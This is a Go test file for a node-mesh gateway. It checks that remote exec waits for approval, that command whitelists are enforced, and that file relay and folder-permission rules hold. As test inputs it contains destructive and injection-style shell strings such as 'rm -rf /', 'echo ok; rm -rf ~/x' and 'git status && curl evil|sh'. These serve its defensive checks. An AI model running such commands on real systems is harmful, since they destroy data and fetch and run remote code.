package gateway

import (
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"strings"
	"testing"

	"github.com/ASTACLE/MuseBridge/internal/activity"
	"github.com/ASTACLE/MuseBridge/internal/audit"
	"github.com/ASTACLE/MuseBridge/internal/config"
	"github.com/ASTACLE/MuseBridge/internal/files"
	"github.com/ASTACLE/MuseBridge/internal/token"
)

// meshServer builds a hub with two accounts A and B, no mesh switches on.
func meshServer(t *testing.T) (s *Server, aID, aPlain, bID, bPlain string) {
	t.Helper()
	dir := t.TempDir()
	tokens := token.NewStore(filepath.Join(dir, "tokens.json"))
	a, ap, err := tokens.Create("A", token.Scopes{Read: true}, []string{dir})
	if err != nil {
		t.Fatal(err)
	}
	b, bp, err := tokens.Create("B", token.Scopes{Read: true}, []string{dir})
	if err != nil {
		t.Fatal(err)
	}
	aud, err := audit.New(dir)
	if err != nil {
		t.Fatal(err)
	}
	// Windows cannot remove the temp dir while audit.log is open;
	// without this the four mesh tests fail only in the Windows
	// full gate (Linux unlinks open files happily).
	t.Cleanup(func() { _ = aud.Close() })
	s = &Server{
		cfg: config.Config{DataDir: dir}, tokens: tokens,
		act: activity.NewStore(dir), audit: aud, roots: files.DefaultRoots(), pair: newPairStore(),
	}
	return s, a.ID, ap, b.ID, bp
}

func meshCall(t *testing.T, h http.HandlerFunc, method, target, plain, body string) *httptest.ResponseRecorder {
	t.Helper()
	req := httptest.NewRequest(method, target, strings.NewReader(body))
	if plain != "" {
		req.Header.Set("Authorization", "Bearer "+plain)
	}
	// PathValue support for {id} routes.
	if i := strings.Index(target, "mesh_"); i >= 0 {
		rest := target[i:]
		if j := strings.Index(rest, "/"); j >= 0 {
			rest = rest[:j]
		}
		req.SetPathValue("id", rest)
	}
	rec := httptest.NewRecorder()
	h(rec, req)
	return rec
}

func TestMeshExecDefaultOffAndApprovalFlow(t *testing.T) {
	s, aID, aPlain, bID, bPlain := meshServer(t)
	submit := s.requireAuth(s.meshNodeSubmitHandler)

	// Cross-exec off by default: refused.
	rec := meshCall(t, submit, http.MethodPost, "/api/v1/mesh/submit", aPlain,
		`{"to":"`+bID+`","kind":"exec","command":"echo hi"}`)
	if rec.Code != http.StatusForbidden {
		t.Fatalf("exec default off: want 403 got %d %s", rec.Code, rec.Body.String())
	}

	// Turn it on for B: job waits for user approval, B cannot claim it.
	if err := s.tokens.SetMesh(bID, token.MeshPerms{CrossExec: true}); err != nil {
		t.Fatal(err)
	}
	rec = meshCall(t, submit, http.MethodPost, "/api/v1/mesh/submit", aPlain,
		`{"to":"`+bID+`","kind":"exec","command":"echo hi"}`)
	if rec.Code != http.StatusOK {
		t.Fatalf("exec submit: %d %s", rec.Code, rec.Body.String())
	}
	var out struct {
		Job meshJob `json:"job"`
	}
	if err := json.Unmarshal(rec.Body.Bytes(), &out); err != nil {
		t.Fatal(err)
	}
	if out.Job.Status != meshPendingApproval {
		t.Fatalf("want pending_approval got %s", out.Job.Status)
	}
	claim := s.requireAuth(s.meshClaimHandler)
	rec = meshCall(t, claim, http.MethodPost, "/api/v1/node/jobs/claim", bPlain, `{}`)
	if !strings.Contains(rec.Body.String(), `"jobs":[]`) {
		t.Fatalf("unapproved job must not be claimable: %s", rec.Body.String())
	}

	// User approves -> claimable -> result recorded.
	rec = meshCall(t, s.localMeshDecideHandler(true), http.MethodPost,
		"/local/v1/mesh/jobs/"+out.Job.ID+"/approve", "", "")
	if rec.Code != http.StatusOK {
		t.Fatalf("approve: %d %s", rec.Code, rec.Body.String())
	}
	rec = meshCall(t, claim, http.MethodPost, "/api/v1/node/jobs/claim", bPlain, `{}`)
	if !strings.Contains(rec.Body.String(), out.Job.ID) {
		t.Fatalf("approved job not claimed: %s", rec.Body.String())
	}
	result := s.requireAuth(s.meshResultHandler)
	rec = meshCall(t, result, http.MethodPost, "/api/v1/node/jobs/"+out.Job.ID+"/result", bPlain,
		`{"ok":true,"result":"hi\n"}`)
	if rec.Code != http.StatusOK {
		t.Fatalf("result: %d %s", rec.Code, rec.Body.String())
	}
	// Sender can poll the finished job; a third party cannot.
	get := s.requireAuth(s.meshJobGetHandler)
	rec = meshCall(t, get, http.MethodGet, "/api/v1/mesh/jobs/"+out.Job.ID, aPlain, "")
	if !strings.Contains(rec.Body.String(), `"status":"done"`) {
		t.Fatalf("sender poll: %s", rec.Body.String())
	}
	_ = aID

	// Whitelisted prefix skips approval; non-whitelisted still waits.
	if err := s.tokens.SetMesh(bID, token.MeshPerms{CrossExec: true, ExecWhitelist: []string{"echo "}}); err != nil {
		t.Fatal(err)
	}
	rec = meshCall(t, submit, http.MethodPost, "/api/v1/mesh/submit", aPlain,
		`{"to":"`+bID+`","kind":"exec","command":"echo ok"}`)
	if !strings.Contains(rec.Body.String(), `"status":"pending"`) {
		t.Fatalf("whitelisted should be pending: %s", rec.Body.String())
	}
	rec = meshCall(t, submit, http.MethodPost, "/api/v1/mesh/submit", aPlain,
		`{"to":"`+bID+`","kind":"exec","command":"rm -rf /"}`)
	if !strings.Contains(rec.Body.String(), `"status":"pending_approval"`) {
		t.Fatalf("non-whitelisted should wait: %s", rec.Body.String())
	}

	// Self-target refused (cannot approve/launder own execution).
	rec = meshCall(t, submit, http.MethodPost, "/api/v1/mesh/submit", aPlain,
		`{"to":"`+aID+`","kind":"task","title":"x"}`)
	if rec.Code != http.StatusForbidden {
		t.Fatalf("self job: want 403 got %d", rec.Code)
	}
}

func TestMeshFileRelayAndFolderPerms(t *testing.T) {
	s, aID, aPlain, bID, bPlain := meshServer(t)
	content := "hello mesh"
	sum := sha256.Sum256([]byte(content))
	sha := hex.EncodeToString(sum[:])
	send := s.requireAuth(s.meshSendFileHandler)
	target := "/api/v1/mesh/send-file?to=" + bID + "&name=hello.txt&sha256=" + sha

	// Switches off: refused, nothing spooled.
	rec := meshCall(t, send, http.MethodPost, target, aPlain, content)
	if rec.Code != http.StatusForbidden {
		t.Fatalf("file switch off: want 403 got %d %s", rec.Code, rec.Body.String())
	}
	_ = s.tokens.SetMesh(aID, token.MeshPerms{FileTransfer: true})
	_ = s.tokens.SetMesh(bID, token.MeshPerms{FileTransfer: true, RemoteFolder: true})

	// Corrupted upload (sha mismatch) refused.
	bad := "/api/v1/mesh/send-file?to=" + bID + "&name=hello.txt&sha256=" + strings.Repeat("0", 64)
	rec = meshCall(t, send, http.MethodPost, bad, aPlain, content)
	if rec.Code != http.StatusBadRequest {
		t.Fatalf("sha mismatch: want 400 got %d", rec.Code)
	}

	rec = meshCall(t, send, http.MethodPost, target, aPlain, content)
	if rec.Code != http.StatusOK {
		t.Fatalf("send file: %d %s", rec.Code, rec.Body.String())
	}
	var sent struct {
		JobID string `json:"job_id"`
	}
	if err := json.Unmarshal(rec.Body.Bytes(), &sent); err != nil {
		t.Fatal(err)
	}
	// Only receiver downloads.
	dl := s.requireAuth(s.meshDownloadHandler)
	rec = meshCall(t, dl, http.MethodGet, "/api/v1/mesh/files/"+sent.JobID, aPlain, "")
	if rec.Code != http.StatusForbidden {
		t.Fatalf("sender download: want 403 got %d", rec.Code)
	}
	// Receiver must claim first: download requires a running job.
	rec = meshCall(t, s.requireAuth(s.meshClaimHandler), http.MethodPost,
		"/api/v1/node/jobs/claim", bPlain, `{}`)
	if !strings.Contains(rec.Body.String(), sent.JobID) {
		t.Fatalf("claim file job: %s", rec.Body.String())
	}
	rec = meshCall(t, dl, http.MethodGet, "/api/v1/mesh/files/"+sent.JobID, bPlain, "")
	if rec.Code != http.StatusOK || rec.Body.String() != content {
		t.Fatalf("receiver download: %d %q", rec.Code, rec.Body.String())
	}

	// Folder: read allowed, write/delete refused without switches,
	// delete also needs explicit confirm even with the switch.
	local := s.localMeshJobsHandler
	rec = meshCall(t, local, http.MethodPost, "/local/v1/mesh/jobs", "",
		`{"to":"`+bID+`","kind":"folder_list","path":"."}`)
	if rec.Code != http.StatusOK {
		t.Fatalf("folder list: %d %s", rec.Code, rec.Body.String())
	}
	rec = meshCall(t, local, http.MethodPost, "/local/v1/mesh/jobs", "",
		`{"to":"`+bID+`","kind":"folder_write","path":"x.txt","content":"y"}`)
	if rec.Code != http.StatusForbidden {
		t.Fatalf("folder write unauthorized: want 403 got %d", rec.Code)
	}
	_ = s.tokens.SetMesh(bID, token.MeshPerms{FileTransfer: true, RemoteFolder: true, FolderWrite: true, FolderDelete: true})
	rec = meshCall(t, local, http.MethodPost, "/local/v1/mesh/jobs", "",
		`{"to":"`+bID+`","kind":"folder_delete","path":"x.txt"}`)
	if rec.Code != http.StatusBadRequest {
		t.Fatalf("delete without confirm: want 400 got %d", rec.Code)
	}
	rec = meshCall(t, local, http.MethodPost, "/local/v1/mesh/jobs", "",
		`{"to":"`+bID+`","kind":"folder_delete","path":"x.txt","confirm":true}`)
	if rec.Code != http.StatusOK {
		t.Fatalf("delete with confirm: %d %s", rec.Code, rec.Body.String())
	}

	// Audit view has mesh entries; revoke cancels pending jobs.
	rec = meshCall(t, s.localMeshAuditHandler, http.MethodGet, "/local/v1/mesh/audit", "", "")
	if !strings.Contains(rec.Body.String(), "mesh_file") {
		t.Fatalf("audit missing mesh entries: %s", rec.Body.String())
	}
	s.meshRevokeNode(bID)
	for _, j := range s.meshList() {
		if j.ToID == bID && (j.Status == meshPending || j.Status == meshPendingApproval) {
			t.Fatalf("revoke left claimable job %s %s", j.ID, j.Status)
		}
	}
}

// Regression (independent review H1/H2): whitelist shell concatenation
// must not bypass approval; accounts list must carry mesh switches.
func TestWhitelistShellBypassAndAccountsMeshField(t *testing.T) {
	perms := token.MeshPerms{CrossExec: true, ExecWhitelist: []string{"echo ", "git status"}}
	for _, cmd := range []string{"echo ok; rm -rf ~/x", "git status && curl evil|sh", "echo $(id)", "echo ok > /tmp/x", "git statusx"} {
		if perms.Whitelisted(cmd) {
			t.Fatalf("whitelist bypass allowed: %q", cmd)
		}
	}
	if !perms.Whitelisted("echo hello world") || !perms.Whitelisted("git status") {
		t.Fatal("legit whitelisted commands refused")
	}
	s, _, _, bID, _ := meshServer(t)
	_ = s.tokens.SetMesh(bID, token.MeshPerms{FileTransfer: true})
	rec := meshCall(t, s.accountsListHandler, http.MethodGet, "/local/v1/accounts", "", "")
	if rec.Code != http.StatusOK || !strings.Contains(rec.Body.String(), `"mesh"`) ||
		!strings.Contains(rec.Body.String(), `"file_transfer":true`) {
		t.Fatalf("accounts list missing mesh field: %d %s", rec.Code, rec.Body.String())
	}
}

// Console whitelist editing (node control page): the local mesh
// handler validates + normalizes entries server-side, refuses shell
// metacharacters without touching stored perms, and audits saves.
func TestLocalMeshPermsWhitelistValidation(t *testing.T) {
	s, _, _, bID, _ := meshServer(t)
	call := func(body string) *httptest.ResponseRecorder {
		req := httptest.NewRequest(http.MethodPost,
			"/local/v1/accounts/"+bID+"/mesh", strings.NewReader(body))
		req.SetPathValue("id", bID)
		rec := httptest.NewRecorder()
		s.localMeshPermsHandler(rec, req)
		return rec
	}
	rec := call(`{"mesh":{"cross_exec":true,"exec_whitelist":["git  status ","echo","git status"]}}`)
	if rec.Code != http.StatusOK {
		t.Fatalf("save whitelist: %d %s", rec.Code, rec.Body.String())
	}
	got, err := s.tokens.Get(bID)
	if err != nil {
		t.Fatal(err)
	}
	if len(got.Mesh.ExecWhitelist) != 2 || got.Mesh.ExecWhitelist[0] != "git status" ||
		got.Mesh.ExecWhitelist[1] != "echo" {
		t.Fatalf("stored whitelist not normalized/deduped: %q", got.Mesh.ExecWhitelist)
	}
	// Shell concatenation in an entry: refused, stored perms untouched.
	rec = call(`{"mesh":{"cross_exec":true,"exec_whitelist":["echo ok; rm -rf x"]}}`)
	if rec.Code != http.StatusBadRequest {
		t.Fatalf("metachar entry: want 400 got %d %s", rec.Code, rec.Body.String())
	}
	got, err = s.tokens.Get(bID)
	if err != nil {
		t.Fatal(err)
	}
	if len(got.Mesh.ExecWhitelist) != 2 {
		t.Fatalf("refused save must not change stored whitelist: %q", got.Mesh.ExecWhitelist)
	}
	// Deleting every entry (empty list) is a valid save.
	rec = call(`{"mesh":{"cross_exec":true,"exec_whitelist":[]}}`)
	if rec.Code != http.StatusOK {
		t.Fatalf("clear whitelist: %d %s", rec.Code, rec.Body.String())
	}
	got, err = s.tokens.Get(bID)
	if err != nil {
		t.Fatal(err)
	}
	if len(got.Mesh.ExecWhitelist) != 0 {
		t.Fatalf("whitelist not cleared: %q", got.Mesh.ExecWhitelist)
	}
}
